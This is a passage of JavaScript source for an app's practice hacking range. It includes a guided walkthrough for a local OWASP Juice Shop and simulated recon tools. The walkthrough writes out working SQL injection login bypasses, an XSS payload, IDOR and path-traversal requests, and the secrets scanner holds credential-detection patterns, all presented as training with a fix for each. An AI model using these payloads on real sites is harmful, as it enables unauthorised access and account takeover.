          usually critical on their own: the SQL injection (or leaked credential) and the upload that executes.
DONE      When status shows every objective ticked: type next to take the next floor (fresh secrets, one more
          technique), or guide list to see where you are, or guide off to leave the walkthrough.
${state('')}`);
    return steps;
  }

  const WALK_INTRO = [
    '══════════════════════════════════════════════════════════════════════',
    ' THE WALKTHROUGH — breaching a site you own, one honest step at a time',
    '══════════════════════════════════════════════════════════════════════',
    '',
    'This walks you through a complete engagement against ONE of your own offline pages: a page you imported into the',
    'Browser, served from this app. The range turns it into a small web app with a staff area, a database, an upload',
    'form and a Linux box behind it — all invented in memory, all switchable with one command.',
    '',
    'WHAT IS REAL HERE',
    '  · the page you imported, and the fact that it is yours',
    '  · the commands, the order and the reasoning — what an engagement actually looks like from the inside',
    '  · the vulnerability classes: SQL injection, broken access control, IDOR, path traversal, SSRF, command',
    '    injection, an upload that executes, and privilege escalation',
    '',
    'WHAT IS NOT REAL HERE',
    '  · every host, IP, user, password, token, flag and file behind the page',
    '  · the network: no socket, no DNS lookup, nothing sent anywhere',
    '  · the damage: the library file is read once and never written; the "root shell" is a string',
    '',
    'HOW TO USE IT',
    '  guide            turn it on (or repeat the step you are on)',
    '  guide list       the ladder, with what the range has ticked',
    '  guide next       move on — only once the range has ticked the current step',
    '  guide 6          jump to step 6 (you can always come back)',
    '  guide intro      these rules again   ·   guide off turns it off',
    '  langs            what this shell can really run (python3, node, sqlite3, Scheme, Prolog, Forth, BASIC …)',
    '                   and it works while the range is open: python3 -c "print(2**10)"',
    '',
    'HOW YOU KNOW YOU DID IT',
    'The range keeps score: each objective it ticks (recon, login, upload, root …) is a real check of the state it',
    'holds, so this walkthrough reads that state instead of taking your word for it. hint is the short answer; this is',
    'the long one, with the reason each step works and the fix for each finding.',
    '',
    WALK_LAW
  ].join('\n');

  function walkMap() {
    const steps = walkSteps(), i = walkInfo();
    const ticked = steps.filter(step => step.objective && i.done.has(step.objective)).length;
    const lines = ['WALKTHROUGH · ' + i.host + (i.ip ? ' (' + i.ip + ')' : '') + ' · floor ' + i.depth +
      (walk.on ? '' : '   (off — type guide to turn it on)'), ''];
    steps.forEach((step, n) => {
      const here = walk.on && n === walk.step;
      lines.push((here ? ' ▶ ' : '   ') + String(n + 1).padStart(2) + '. ' +
        (step.objective && i.done.has(step.objective) ? '[x] ' : '[ ] ') + step.title);
    });
    lines.push('', '  ' + ticked + ' of ' + steps.length + ' steps ' + (ticked === 1 ? 'has' : 'have') + ' its objective ticked by the range.');
    lines.push(i.depth < 5
      ? '  Floor ' + (i.depth + 1) + ' adds another technique and becomes another step: finish this ladder, then type next.'
      : '  Deeper floors keep adding techniques, and each one appears here as its own step.');
    return lines.join('\n');
  }

  function paintWalk(index) {
    const steps = walkSteps(), info = walkInfo();
    const at = Math.max(0, Math.min(steps.length - 1, Number(index) || 0));
    walk.on = true; walk.step = at;
    const step = steps[at];
    const ticked = steps.filter(s => s.objective && info.done.has(s.objective)).length;
    const state = !step.objective ? 'no objective to tick: read it, then guide next'
      : info.done.has(step.objective) ? 'DONE — the range has ticked “' + step.objective + '”'
      : 'NOT YET — the range has not ticked “' + step.objective + '”';
    return [
      '══════════════════════════════════════════════════════════════════════',
      ' STEP ' + (at + 1) + ' OF ' + steps.length + ' · ' + step.title.toUpperCase(),
      '══════════════════════════════════════════════════════════════════════',
      ' Target  ' + info.host + (info.ip ? ' (' + info.ip + ')' : '') + ' · floor ' + info.depth
    ].concat(step.lines, [
      '',
      '──────────────────────────────────────────────────────────────────────',
      ' NOW     ' + state,
      ' SCORE   ' + ticked + ' of ' + steps.length + ' steps ticked by the range',
      ' NEXT    ' + (at === steps.length - 1 ? 'next (another floor) or guide off' : 'guide next') +
        ' · guide list · guide ' + (at + 1) + ' again · guide off',
      ' STUCK   hint (the short answer) · reset-target (fresh secrets, same floor) · exploit (the whole chain)'
    ]).join('\n');
  }

  async function guideCommand(arg) {
    const words = String(arg == null ? '' : arg).trim();
    const sub = words.toLowerCase();
    if (/^(off|stop|end|quit)$/.test(sub)) {
      walk.on = false;
      return 'Walkthrough off. The range is still open — type help for its commands, loot for what you took, or guide to turn the walkthrough back on.';
    }
    if (!breach) {
      const targetArg = sub && !/^(intro|rules|law|legal|start|begin|on|restart|list|steps|ladder|where|check|progress|map|next|n|continue|go|\d+)$/.test(sub) ? words : '';
      const started = await startBreach(targetArg);
      if (!breach) return started;
      walk = { on: true, step: 0 };
      return started + '\n\n' + WALK_INTRO + '\n\n' + paintWalk(0);
    }
    if (!sub) {
      if (walk.on) return paintWalk(walk.step);
      walk = { on: true, step: 0 };
      return WALK_INTRO + '\n\n' + paintWalk(0);
    }
    if (/^(intro|rules|law|legal|start|begin|on|restart)$/.test(sub)) {
      walk = { on: true, step: 0 };
      return WALK_INTRO + '\n\n' + paintWalk(0);
    }
    if (/^(list|steps|ladder|where|check|progress|map)$/.test(sub)) return walkMap();
    if (/^(next|n|continue|go)$/.test(sub)) {
      walk.on = true;
      const steps = walkSteps(), info = walkInfo();
      const step = steps[walk.step];
      if (step && step.objective && !info.done.has(step.objective)) {
        return ['Not yet — step ' + (walk.step + 1) + ' is still open: ' + step.title,
          'The range has not ticked “' + step.objective + '”, and it only ticks when the target is really in that state.',
          '', '  hint               the range’s next concrete command',
          '  guide ' + (walk.step + 1) + '               read this step again',
          '  guide ' + (walk.step + 2) + '               skip ahead anyway (you can always come back)'].join('\n');
      }
      if (walk.step >= steps.length - 1) {
        const left = steps.filter(s => s.objective && !info.done.has(s.objective)).length;
        return ['You are on the last step of this floor’s ladder.' + (left ? ' ' + left + ' objective' + (left === 1 ? '' : 's') + ' are still open — status lists them.' : ''),
          '', '  next            take the next floor: fresh secrets, one more technique, a new ladder',
          '  loot            what you collected · note <text> to write it down',
          '  reset-target    roll new secrets on this floor and run the chain again',
          '  guide off       leave the walkthrough (the range stays open)'].join('\n');
      }
      return paintWalk(walk.step + 1);
    }
    if (/^\d+$/.test(sub)) {
      const steps = walkSteps(), n = Number(sub);
      if (n < 1 || n > steps.length) return 'There are ' + steps.length + ' steps: guide 1 … guide ' + steps.length + ' (guide list shows them).';
      return paintWalk(n - 1);
    }
    return ['usage: guide [list|next|<n>|intro|off]', '',
      '  guide          turn the walkthrough on (or repeat the step you are on)',
      '  guide list     every step, with what the range has ticked',
      '  guide next     move on once the range has ticked the current step',
      '  guide 7        jump to step 7',
      '  guide intro    the rules of engagement · guide off turns it off'].join('\n');
  }

  /* ---- driving the app itself: `app …` ----------------------------------------------------------------------- */
  /* The shell can do what a user's own buttons do, because every action here goes through the same public objects
     the app itself uses (A.showTab, A.chat, A.notes, A.settings, OA_THEMES …). Nothing below can reach a part of
     the app the interface does not already offer, and nothing leaves this computer. */
  const appTabs = () => {
    const tabs = (typeof A !== 'undefined' && A.tabs) ? A.tabs : {};
    const list = [];
    for (const [id, meta] of Object.entries(tabs)) if (meta && !meta.hidden) list.push({ id, label: String(meta.label || id) });
    return list;
  };
  const tabPick = key => {
    const want = String(key == null ? '' : key).trim().toLowerCase();
    if (!want) return null;
    const list = appTabs();
    return list.find(t => t.id.toLowerCase() === want) ||
      list.find(t => t.label.toLowerCase() === want) ||
      list.find(t => t.id.toLowerCase().startsWith(want)) ||
      list.find(t => t.label.toLowerCase().includes(want)) || null;
  };
  const appState = () => {
    const cur = (typeof A !== 'undefined' && A.cur) ? A.cur : '';
    const label = (appTabs().find(t => t.id === cur) || {}).label || cur || '(none)';
    let theme = '';
    try { theme = (window.OA_THEMES && window.OA_THEMES.get()) || ''; } catch (e) { theme = ''; }
    return 'tab     ' + cur + ' — ' + label + '\ntheme   ' + (theme || '(default)') + '\nmodel   ' + ((typeof A !== 'undefined' && A.modelOrder && A.modelOrder.get && A.modelOrder.get()) || '(chat default)');
  };
  async function appCommand(rest) {
    const w = argvOf(rest), sub = (w[0] || '').toLowerCase(), arg = w.slice(1).join(' ');
    const usage = [
      'app — drive Moundshroud from the shell. Everything a button does, a command can do.',
      '  app                     where the app is right now, with every tab',
      '  app tabs                every tab, by id and name',
      '  app open <tab>          switch to a tab (home, chat, web, lib, notes, study, cyber, play, …)',
      '  app theme [name]        list the themes, or apply one',
      '  app status              the tab you are on, the theme and the model',
      '  app note <text>         write a note into Notes',
      '  app ask <question>      ask Chat a question',
      '  app search <text>       search the offline libraries in the Browser',
      '  app settings [page]     open Settings (privacy, appearance, shortcuts, …)',
      '  app toast <text>        show a message inside the app',
      '  app play [game]         open Games, or one game by its id (chess, weblab, …)',
      '  app stop                stop the AI reply that is running',
      '',
      'These all work on this app only. The shell never touches another program on the PC.'
    ].join('\n');
    if (!sub || /^(help|\?)$/.test(sub)) {
      return usage + '\n\nTABS\n' + appTabs().map(t => '  ' + t.id.padEnd(12) + t.label).join('\n') + '\n\nNOW\n' + appState();
    }
    if (/^(tabs|list)$/.test(sub)) return appTabs().map(t => '  ' + t.id.padEnd(12) + t.label + (A.cur === t.id ? '   ← you are here' : '')).join('\n');
    if (/^(status|state|where)$/.test(sub)) return appState();
    if (/^(open|go|cd)$/.test(sub)) {
      const tab = tabPick(arg);
      if (!tab) {
        const { CW } = fakeWorld();
        const at = arg ? fakePick(CW, arg, { create: true }) : null;
        if (at && at.site) {
          return await openInBrowser({ kind: at.hub ? 'hub' : 'fake', hub: !!at.hub, id: at.site.host, title: at.site.brand, site: at.site, path: at.path });
        }
        return 'app open: no tab or website matches “' + arg + '”.\n' + appTabs().map(t => '  ' + t.id + '  ' + t.label).join('\n');
      }
      try { A.showTab(tab.id); } catch (e) { return 'app open: ' + String(e && e.message || e); }
      return 'Opened “' + tab.label + '”.';
    }
    if (/^(theme|themes)$/.test(sub)) {
      const all = (window.OA_THEMES && window.OA_THEMES.list) ? window.OA_THEMES.list : [];
      if (!all.length) return 'Themes are not available yet.';
      if (!arg) return all.map(t => '  ' + String(t.id).padEnd(12) + (t.name || t.id) + (window.OA_THEMES.get() === t.id ? '   ← in use' : '')).join('\n');
      const want = arg.toLowerCase();
      const theme = all.find(t => String(t.id).toLowerCase() === want) || all.find(t => String(t.name || '').toLowerCase() === want) || all.find(t => String(t.name || '').toLowerCase().includes(want));
      if (!theme) return 'app theme: no theme matches “' + arg + '”. Try: ' + all.map(t => t.id).join(', ');
      window.OA_THEMES.apply(theme.id);
      return 'Theme set to ' + (theme.name || theme.id) + '.';
    }
    if (/^(note|notes|write)$/.test(sub)) {
      if (!arg) return 'app note <text> — write it into Notes.';
      if (!A.notes || !A.notes.create) return 'Notes is not loaded yet. Open it once, then try again.';
      await A.notes.create(arg.split('\n')[0].slice(0, 60), arg);
      return 'Saved to Notes.';
    }
    if (/^(ask|chat|ai)$/.test(sub)) {
      if (!arg) return 'app ask <question> — it goes to Chat.';
      if (!A.chat || !A.chat.ask) return 'Chat is not loaded yet. Open it once, then try again.';
      try { A.showTab('chat'); } catch (e) { }
      A.chat.ask(arg);
      return 'Asked Chat: ' + arg.slice(0, 120);
    }
    if (/^(search|find)$/.test(sub)) {
      if (!arg) return 'app search <text> — it searches the offline libraries in the Browser.';
      try { A.showTab('web'); } catch (e) { }
      setTimeout(() => { try { A.websearch.search(arg); } catch (e) { } }, 350);
      return 'Searching the offline libraries for “' + arg + '” in the Browser.';
    }
    if (/^(settings|prefs|preferences)$/.test(sub)) {
      if (!A.settings || !A.settings.open) return 'Settings is not loaded yet.';
      A.settings.open(arg);
      return 'Opened Settings' + (arg ? ' at ' + arg : '') + '.';
    }
    if (/^(toast|say|notify)$/.test(sub)) {
      if (!arg) return 'app toast <text>';
      if (A.toast) A.toast(arg);
      return '(shown in the app) ' + arg;
    }
    if (/^(play|game)$/.test(sub)) {
      try { A.showTab('play'); } catch (e) { }
      if (!arg) return 'Opened Games.';
      if (!A.play || !A.play.open) return 'Games is not loaded yet.';
      try {
        if (A.play.games && A.play.games[arg]) { A.play.open('arcade', arg); return 'Opened the game “' + arg + '”.'; }
        A.play.open(arg); return 'Opened Games › ' + arg + '.';
      } catch (e) { return 'app play: ' + String(e && e.message || e); }
    }
    if (/^(stop|halt)$/.test(sub)) {
      if (A.chat && A.chat.stop) A.chat.stop();
      if (mcode && mcode.interrupt) mcode.interrupt();
      return 'Stopped what was running.';
    }
    return usage;
  }

  /* ---- OWASP Juice Shop: the real practice target, driven from the shell -------------------------------------- */
  /* The app can start a real (deliberately vulnerable) Juice Shop on this PC and show it in the Cyber tab; the shell
     talks to the same switches. It is the one target here that is a real server: it is local, it is meant to be broken
     into, and it must never be pointed at anything else. */
  const juiceSteps = () => [
    { t: 'Get it running and find the map', lines: [
      'The shop is a real server on this PC, mirrored into the Browser tab by a small proxy.',
      'juice start                        boots it (the first launch builds its database)',
      'juice open                         shows it in the Browser tab',
      'The score board is the map of every challenge, at  #/score-board  — but the menu does not',
      'link to it. Open it by typing the address yourself: http://127.0.0.1:3018/#/score-board'] },
    { t: 'Log in as the admin with SQL injection', lines: [
      'Go to  #/login . The email field glues your text into SQL. Type:',
      "   ' OR 1=1--           (the password can be anything)",
      'You are in as  admin@juice-sh.op . EXPECT: the basket and the admin menu appear.',
      'WHY: the quote closes the email string, OR 1=1 matches the first row, -- discards the rest.',
      'FIX: parameterised queries; never build a WHERE clause from strings.'] },
    { t: 'Take over Jim’s account', lines: [
      'The same form, a different name. Try:',
      "   jim@juice-sh.op'--",
      'EXPECT: you are signed in as Jim without his password. One quote, one comment, one account.',
      'FIX: as above, plus rate-limit and alert on failed logins.'] },
    { t: 'Reflected XSS in the product search', lines: [
      'The search box prints your text into the page. Open:',
      '   http://127.0.0.1:3018/#/search?q=<iframe src="javascript:alert(`xss`)">',
      'EXPECT: an alert box fires. That is script you supplied, running in the shop’s origin.',
      'FIX: encode output, and send a Content-Security-Policy that forbids inline script.'] },
    { t: 'Read another customer’s basket (IDOR)', lines: [
      'After signing in, open the developer tools (F12) and copy your token from the request to',
      '   GET /rest/basket/<n>     with header   Authorization: Bearer <token>',
      'Change the number to somebody else’s (1 is the admin’s) and send it again.',
      'EXPECT: their basket, their items. The server never asks whose basket it is.',
      'FIX: authorise the object against the token subject, not just the session.'] },
    { t: 'Read files with path traversal', lines: [
      'The complaint form offers a file picker that fetches files for you:',
      '   http://127.0.0.1:3018/#/ftp/package.json.bak%2500.md',
      '   http://127.0.0.1:3018/ftp/legal.md',
      'EXPECT: the server hands over a file that was never meant to be public. The %2500 is a doubly',
      'encoded null byte, which is the trick the challenge teaches.',
      'FIX: resolve against a fixed base and reject anything that escapes it.'] },
    { t: 'Forge the token: what a JWT really trusts', lines: [
      'Sign in, then look at the token the shop returns (developer tools → Network → login).',
      'Paste it into Moundshroud’s JWT decoder (Cyber › Toolkit › JWT decoder) and read the payload:',
      '   sub, email, role, iat, exp — all readable by anyone, and none of it is a secret.',
      'EXPECT: you can read your own identity, and see that the only thing protecting it is the signature.',
      'FIX: verify the signature and the algorithm server-side, keep the lifetime short, and never',
      'put anything in a token you would not show the user.'] },
    { t: 'Write it up, then stop', lines: [
      'The score board tracks what you solved. In a real assessment you would stop at the first proof',
      'of each finding, screenshot the request and the response, and write: title, severity, host,',
      'evidence, impact in business words, the fix, and how the fix will be retested.',
      'juice stop                         shuts the shop down when you are done'] }
  ];
  /* `breach juice` targets the one real program in the range: it boots the shop, opens it in the Browser tab, and
     hands the engagement to the real checks (juice pentest) and the real walkthrough (juice guide). Nothing here is
     simulated for this target, so it never pretends a drawing is the shop. */
  async function juiceBreach() {
    breach = null; breachItem = null; syncTargetHelp();
    const st = await juiceCall('/api/juiceshop/start', {});
    const url = (st && st.url) || 'http://127.0.0.1:3018/';
    if (st && st.up) {
      try { if (A.lib && A.lib.init) await A.lib.init(); if (A.lib && A.lib.openUrl) A.lib.openUrl(url, 'OWASP Juice Shop'); } catch (err) { }
    }
    return [
      'BREACH RANGE · OWASP Juice Shop · ' + (st && st.up ? url : 'starting'),
      '  the real program on this PC (127.0.0.1:3017, framed on 3018) — not a drawn site: this one answers for real',
      '  ' + (st && st.up ? 'It is up and open in the Browser tab. Sign in, then break it.'
        : 'It is starting; the first launch builds its database, up to a minute. Run `juice` to check.'),
      '',
      '  juice pentest        attack the running shop and print the findings report',
      '  juice guide [n]      the walkthrough: login SQLi, XSS, IDOR, path traversal, tokens',
      '  juice open           bring it back in the Browser tab',
      '  juice stop           shut it down when you are done',
      '',
      'The rest of the range is simulated; this target is a real local server that exists to be broken into.',
      'Never point these techniques at a site you do not own or have written permission to test.'
    ].join('\\n');
  }
  async function juiceCall(path, body) {
    try {
      const r = await fetch(path, body === undefined ? { cache: 'no-store' } : { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body || {}) });
      return await r.json();
    } catch (e) { return { error: String(e && e.message || e) }; }
  }
  async function juiceCommand(rest) {
    const w = argvOf(rest), sub = (w[0] || 'status').toLowerCase();
    const line = st => st && st.up
      ? 'Juice Shop is running at ' + st.url + '  (open it with  juice open ; the server itself is on 127.0.0.1:3017)'
      : st && st.starting ? 'Juice Shop is starting… the first launch builds its database, up to a minute.'
      : st && st.installed === false ? 'Juice Shop is not installed in the runtime folder.'
      : 'Juice Shop is not running.  juice start  boots it.';
    if (/^(help|\?)$/.test(sub)) {
      return ['juice — OWASP Juice Shop, the real practice target, from this shell',
        '  juice                 is it up?',
        '  juice start           boot it on this PC (first run takes up to a minute)',
        '  juice stop            shut it down',
        '  juice open            show it in the Browser tab',
        '  juice pentest         attack the running shop from here and print the findings report',
        '  juice guide [n]       the walkthrough for the site itself: login SQLi, XSS, IDOR, traversal, tokens',
        '  breach juice          target the real shop from the breach range (boots it, opens the Browser)',
        '',
        'Juice Shop is deliberately vulnerable and local. Attack it freely; never point these techniques at',
        'a site you do not own or have written permission to test.'].join('\n');
    }
    if (/^(status|state|)$/.test(sub)) return line(await juiceCall('/api/juiceshop/status'));
    if (/^(start|up|boot)$/.test(sub)) {
      const r = await juiceCall('/api/juiceshop/start', {});
      return line(r) + (r && r.error ? '\n' + r.error : '');
    }
    if (/^(stop|down|kill)$/.test(sub)) return 'Juice Shop stopped.\n' + line(await juiceCall('/api/juiceshop/stop', {}));
    if (/^(open|show|browser)$/.test(sub)) {
      const st = await juiceCall('/api/juiceshop/status');
      if (!st || !st.up) return line(st);
      try {
        if (A.lib && A.lib.init) await A.lib.init();
        if (A.lib && A.lib.openUrl) { A.lib.openUrl(st.url, 'OWASP Juice Shop'); return 'Opened Juice Shop in the Browser tab: ' + st.url; }
      } catch (e) { }
      return 'It is running at ' + st.url + ' — open the Browser tab and type that address.';
    }
    if (/^(pentest|test|attack|scan|probe)$/.test(sub)) {
      const st = await juiceCall('/api/juiceshop/status');
      if (!st || !st.up) return line(st) + '\nRun  juice start  first — the pentest needs the shop up.';
      return paintPentest(await juiceCall('/api/juiceshop/pentest', {}));
    }
    if (/^(guide|walk|tutorial|steps)$/.test(sub)) {
      const steps = juiceSteps(), n = parseInt(w[1], 10);
      if (!isNaN(n) && n >= 1 && n <= steps.length) return paintJuice(steps[n - 1], n, steps.length);
      return ['THE JUICE SHOP WALKTHROUGH — the site itself, challenge by challenge',
        '  Target  OWASP Juice Shop, running on this PC (deliberately vulnerable, meant to be broken into)',
        '  Why     it is the standard practice target, and the bugs are the same ones real sites ship',
        '  Use     juice guide <n> for one step · juice start boots it first · juice open shows it',
        ''].concat(steps.map((s, i) => '  ' + String(i + 1).padStart(2) + '. ' + s.t)).join('\n');
    }
    return 'usage: juice [start|stop|open|pentest|guide [n]]\nType juice for where it stands.';
  }
  const SEVNAME = { critical: 'CRITICAL', high: 'HIGH', medium: 'MEDIUM', low: 'LOW' };
  function paintPentest(r) {
    if (!r || r.error) return 'juice pentest: ' + ((r && r.error) || 'no answer from the app server');
    const out = [
      '──────────────────────────────────────────────────────────────────────',
      ' PENTEST · OWASP JUICE SHOP · THIS COMPUTER ONLY',
      ' target   ' + r.target + '   ·   version ' + (r.version || 'unknown'),
      ' result   ' + (r.findings || []).length + ' finding(s) from ' + r.checks + ' checks' +
        (r.control ? '   ·   control passed: an anonymous request is refused' : ''),
      '──────────────────────────────────────────────────────────────────────'
    ];
    if (!(r.findings || []).length) out.push('', ' Nothing exploitable answered. That is odd for Juice Shop — check that it is really running.');
    (r.findings || []).forEach((f, i) => {
      out.push('', ' ' + (i + 1) + '. [' + (SEVNAME[f.severity] || String(f.severity).toUpperCase()) + '] ' + f.title,
        '    saw   ' + f.evidence,
        '    why   ' + f.impact,
        '    fix   ' + f.fix);
    });
    out.push('', ' Each line is proof of a bug, not a full assessment: reproduce it, capture the request and the response,');
    out.push(' then write it up with severity, host, evidence, impact in business words, and the fix.');
    out.push(' juice guide  walks the same site by hand, and  juice stop  shuts it down.');
    return out.join('\n');
  }
  const paintJuice = (s, n, total) => [
    '──────────────────────────────────────────────────────────────────────',
    ' STEP ' + n + ' OF ' + total + ' · ' + s.t.toUpperCase(),
    '──────────────────────────────────────────────────────────────────────'
  ].concat(s.lines, ['', ' NEXT  juice guide ' + Math.min(total, n + 1) + '   ·   juice guide (the ladder)']).join('\n');

  /* ---- the Toolkit's tools, from the shell: `tools` / `tool <id>` --------------------------------------------- */
  /* Every tool the Cyber tab has is also a command, so a terminal user never has to leave the shell. They run in the
     app's own server (lib/cybertools.js) and only look, read or ask. */
  const TOOL_ARGS = {
    dns: ['host'], ipinfo: ['host'], reverse: ['host'], whois: ['host'], subdomains: ['host'],
    portscan: ['host', 'ports'], tlscert: ['host'], headers: ['url'], fingerprint: ['url'], traceroute: ['host'],
    hashid: ['hash'], hashcrack: ['hash', 'words'], hashmake: ['text'],
    secrets: ['path'], strings: ['path'], hashdir: ['path']
  };
  const TOOL_GET = { mynetwork: 1, wifi: 1, connections: 1 };
  const TOOL_LINE = {
    dns: 'every DNS record behind a name', ipinfo: 'who owns an address', reverse: 'the name set for an IP',
    whois: 'who registered a domain', subdomains: 'other names under a domain', portscan: 'which ports are open',
    tlscert: 'a site’s HTTPS certificate', headers: 'missing security headers', fingerprint: 'what a site is built with',
    traceroute: 'every router between here and a host', mynetwork: 'devices on your own network', wifi: 'Wi-Fi networks nearby',
    connections: 'who this PC is talking to', hashid: 'name a hash from its shape', hashcrack: 'try words against a hash',
    hashmake: 'make MD5/SHA hashes of text', secrets: 'scan your files for keys and tokens',
    strings: 'readable text inside a file', hashdir: 'SHA-256 of every file in a folder'
  };
  const prettyJson = r => { try { return JSON.stringify(r, null, 2).slice(0, 8000); } catch (e) { return String(r); } };
  function toolText(id, r) {
    if (!r) return '(no answer)';
    if (r.error) return 'error: ' + r.error;
    /* every answer names the target it is about, so a tool never answers anonymously about a site */
    const who = r.host || r.path || (r.url ? String(r.url).split('://').pop().split('/')[0] : '');
    const lead = who ? 'target  ' + who + (r.ip && r.ip !== who ? '  (' + r.ip + ')' : '') + '\n' : '';
    const body = id === 'dns' ? ((r.records || []).map(x => x.type.padEnd(6) + x.value + '   ' + (x.note || '')).join('\n') || (r.note || 'no records'))
      : id === 'portscan' ? ((r.open || []).map(p => String(p.port).padEnd(6) + 'open   ' + (p.service || '')).join('\n') || (r.note || 'no open ports'))
      : id === 'hashmake' ? Object.entries(r.hashes || {}).map(([a, h]) => a.toUpperCase().padEnd(8) + h).join('\n')
      : id === 'hashid' ? ((r.guesses || []).map(g => g.name).join('\n') || (r.error || ''))
      : id === 'hashcrack' ? (r.cracked ? 'cracked: ' + r.password + '  (' + r.algo + ', after ' + r.tried + ' tries)' : 'not cracked after ' + r.tried + ' tries. ' + (r.note || ''))
      : id === 'secrets' ? ((r.findings || []).map(f => f.file + ':' + f.line + '  ' + f.rule + '  ' + f.preview).join('\n') +
          ((r.findings || []).length ? '\n' + r.findings.length + ' hit(s) in ' + r.scanned + ' files. ' + (r.note || '') : 'nothing found in ' + r.scanned + ' files.'))
      : id === 'strings' ? ((r.strings || []).join('\n') || (r.note || 'no readable text'))
      : id === 'hashdir' ? ((r.files || []).map(f => f.sha256 + '  ' + f.file).join('\n') || (r.note || 'no files'))
      : id === 'headers' ? (r.grade ? 'grade ' + r.grade + ' (' + r.score + '/100)\npresent: ' + (r.present || []).map(x => x.name).join(', ') + '\nmissing: ' + (r.missing || []).map(x => x.name).join(', ') : prettyJson(r))
      : id === 'whois' ? (Object.entries(r.facts || {}).filter(([, v]) => v).map(([k, v]) => k.padEnd(12) + v).join('\n') || prettyJson(r))
      : id === 'connections' ? ((r.connections || []).slice(0, 60).map(c => (c.program || '?').padEnd(16) + c.local + '  ->  ' + (c.remote || '-') + '  ' + c.state).join('\n') || (r.note || 'none'))
      : prettyJson(r);
    return lead + body;
  }
  /* ---- Cyber Desktop websites for `tool <name>` (no real network traffic ever leaves for fake sites) ---------- */
  function fakeToolAnswer(id, body) {
    const raw = String(body.host || body.url || body.path || '').trim();
    if (!raw) return null;
    const { CW } = fakeWorld();
    const inCyber = typeof A !== 'undefined' && A.cur === 'cyber';
    /* for file-path tools (`secrets`, `strings`), only treat the argument as a website when it is NOT a local file */
    if (id === 'secrets' || id === 'strings') {
      const files = workFiles();
      const rel = normRel(raw);
      if (rel && rel in files) return null;
      if (!(/^(?:current|@current|active|here|web|virus|trapped|malware|portal|search)\b/i.test(raw) || isHubTarget(raw) ||
        /^https?:\/\//i.test(raw) || /^\d{1,3}(?:\.\d{1,3}){3}(?:\/|$)/.test(raw) || /\.[a-z]{2,12}(?::\d+)?(?:\/|$)/i.test(raw))) return null;
    }
    const allowCreate = inCyber || /^(?:web|virus|trapped|malware|current|@current|active|here)\b/i.test(raw) ||
      /\.example(?:\/|$|:)/i.test(raw) || /^10\.14\./.test(raw) || isHubTarget(raw);
    const at = fakePick(CW, raw, { create: allowCreate });
    if (!at || !at.site) return null;
    const s = at.site, host = s.host, ip = s.ip || '10.14.1.2';
    const trap = !!(s.trapped && s.virus);
    if (id === 'dns') {
      const records = [
        { type: 'A', value: ip, note: 'Cyber Desktop simulated IPv4' },
        { type: 'MX', value: 'mail.' + host, note: 'Mail server (priority 10)' },
        { type: 'NS', value: 'ns1.' + host, note: 'Name server' },
        { type: 'TXT', value: 'v=spf1 ip4:' + ip + ' -all', note: 'SPF record' }
      ];
      return { host, records };
    }
    if (id === 'reverse') return { ip, names: [host], note: 'Cyber Desktop simulated host' };
    if (id === 'ipinfo') return { ip, host, org: s.brand + ' (Cyber Desktop simulated)', network: s.hub ? '127.0.0.0/8' : '10.14.0.0/16', category: s.kind };
    if (id === 'whois') {
      return {
        facts: {
          domain: host.toUpperCase(), brand: s.brand, category: s.kind, ip,
          registrar: s.hub ? 'Moundshroud Local Registry' : 'Moundshroud Cyber Desktop Registry (simulated)',
          created: new Date(s.createdAt || Date.now()).toISOString().slice(0, 10),
          admin: s.adminLogin || ('admin@' + host),
          nameserver: 'ns1.' + host,
          safety: 'no reputation data (simulated registry)'
        }
      };
    }
    if (id === 'subdomains') {
      const found = ['www.' + host, 'api.' + host, 'mail.' + host, 'admin.' + host];
      return { host, ip, subdomains: found, note: 'Cyber Desktop simulated DNS — nothing left this page.' };
    }
    if (id === 'portscan') {
      const open = [
        { port: 22, service: 'SSH (OpenSSH 8.9p1)' },
        { port: 80, service: 'HTTP (nginx/1.24.0)' },
        { port: 443, service: 'HTTPS (nginx/1.24.0 · PHP/8.2.12)' }
      ];
      if (trap) open.push({ port: 8080, service: 'HTTP-alt (nginx 1.18.0)' });
      return { host, ip, scanned: 22, open, note: 'Cyber Desktop simulated scan — zero packets sent.' };
    }
    if (id === 'tlscert') {
      const from = new Date(s.createdAt || Date.now() - 86400000 * 30).toUTCString();
      const to = new Date(Date.now() + 86400000 * 300).toUTCString();
      return {
        host, ip, subject: host, issuer: 'Moundshroud Practice CA (simulated)',
        altNames: [host, 'www.' + host, 'api.' + host], validFrom: from, validTo: to,
        daysLeft: 300, expired: false, protocol: 'TLSv1.3', cipher: 'TLS_AES_256_GCM_SHA384',
        note: 'Simulated certificate.'
      };
    }
    if (id === 'headers') {
      return {
        host, ip, url: 'https://' + host + (at.path || '/'), grade: 'D', score: 35,
        present: [{ name: 'X-Content-Type-Options' }, { name: 'Server (nginx/1.24.0)' }],
        missing: [{ name: 'Content-Security-Policy' }, { name: 'Strict-Transport-Security' }, { name: 'X-Frame-Options' }, { name: 'HttpOnly on session cookie' }]
      };
    }
    if (id === 'fingerprint') {
      const ans = serveTarget(at, 'GET');
      return {
        url: 'https://' + host + (at.path || '/'), status: ans.status, brand: s.brand, category: s.kind, ip,
        server: 'nginx/1.24.0', runtime: 'PHP/8.2.12',
        routes: CW && CW.routes && !s.hub ? CW.routes(s).slice(0, 12) : ['/', '/robots.txt', '/api/repos']
      };
    }
    if (id === 'traceroute') {
      return {
        host, ip,
        hops: [
          { hop: 1, addr: '10.14.0.1', name: 'cd-gateway.local', ms: '0.31 ms' },
          { hop: 2, addr: '10.14.0.254', name: 'cd-core.local', ms: '0.58 ms' },
          { hop: 3, addr: ip, name: host, ms: '0.84 ms' }
        ],
        note: 'Cyber Desktop simulated route — no packet left this page.'
      };
    }
    if (id === 'secrets') {
      const findings = [];
      if (!s.hub && !s.portal) {
        const envAns = CW.serveSilent ? CW.serveSilent(s, '/.env', 'GET') : serveTarget({ site: s, path: '/.env' }, 'GET');
        String(envAns.body || '').split('\n').forEach((line, idx) => {
          if (/PASSWORD|APP_KEY|ADMIN_PATH|ADMIN_EMAIL/.test(line)) {
            const [k, v] = line.split('=');
            findings.push({ file: 'https://' + host + '/.env', line: idx + 1, rule: k, preview: k + '=' + (v ? v.slice(0, 6) + '…' : '') });
          }
        });
      }
      if (trap) {
        findings.push({ file: 'https://' + host + s.virus.scriptPath, line: 1, rule: 'SUSPICIOUS_SCRIPT', preview: 'obfuscated dropper (' + s.virus.vector + ')' });
      }
      return { host, ip, scanned: trap ? 3 : 2, findings, note: 'Scanned simulated Cyber Desktop site ' + host + ' (nothing left this page).' };
    }
